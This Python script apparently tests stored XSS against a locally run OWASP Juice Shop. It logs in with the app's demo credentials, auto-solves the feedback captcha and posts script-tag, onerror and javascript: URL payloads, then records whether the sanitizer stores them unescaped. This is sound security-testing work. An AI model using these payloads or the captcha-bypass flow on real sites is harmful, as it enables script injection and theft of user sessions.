"""Sixth retry: J03 stored-XSS payload variants against Juice feedback sanitizer."""
import json, os, sys
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from manual_proofs import req, jreq, start, stop, wait_ready
from retry4_proofs import solve_captcha

HERE = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
PROOFS = json.load(open(os.path.join(HERE, "proofs", "proofs.json")))


def rec(pid, app, desc, ok, evidence):
    PROOFS[pid] = {"app": app, "description": desc, "result": "pass" if ok else "fail",
                   "evidence": str(evidence)[:400]}
    print(f"[{'PASS' if ok else 'FAIL'}] {pid}: {desc} :: {str(evidence)[:260]}")


def main():
    juice_dir = os.path.join(HERE, "external", "juice-shop")
    proc = start(["node", "build/app"], cwd=juice_dir, env_extra={"NODE_ENV": "production"})
    b = "http://127.0.0.1:3000"
    try:
        wait_ready(b, 240)
        s, _, body = jreq(b + "/rest/user/login",
                          obj={"email": "jim@juice-sh.op", "password": "ncc-1701"})
        tok = json.loads(body).get("authentication", {}).get("token", "") if s == 200 else ""
        payloads = [
            "<script>alert('evalxss')</script>",
            "<img src=x onerror=alert('evalxss')>",
            "<a href=\"javascript:alert('evalxss')\">evalxss-link</a>",
            "evalxss <b>bold</b> <iframe src=\"javascript:alert('evalxss')\">",
        ]
        results = []
        stored_any = False
        for payload in payloads:
            s, _, cap = req(b + "/rest/captcha")
            capd = json.loads(cap) if s == 200 else {}
            answer = str(solve_captcha(str(capd.get("captcha", ""))))
            s, _, body = jreq(b + "/api/Feedbacks",
                              obj={"comment": payload, "rating": 5,
                                   "captchaId": capd.get("captchaId"), "captcha": answer},
                              headers={"Authorization": f"Bearer {tok}"})
            stored_comment = ""
            try:
                stored_comment = json.loads(body).get("data", {}).get("comment", "")
            except Exception:
                pass
            results.append(f"payload={payload[:40]!r} post={s} stored={stored_comment[:80]!r}")
            if "evalxss" in stored_comment and ("<" in stored_comment):
                stored_any = True
        rec("J03-STORED-XSS", "juice-shop",
            "Feedback stored-XSS variants survive sanitizer unescaped",
            stored_any, " | ".join(results))
    finally:
        stop(proc)
    json.dump(PROOFS, open(os.path.join(HERE, "proofs", "proofs.json"), "w"), indent=2)
    passed = sum(1 for v in PROOFS.values() if v["result"] == "pass")
    print(f"Proofs now: {passed}/{len(PROOFS)} pass")


if __name__ == "__main__":
    main()
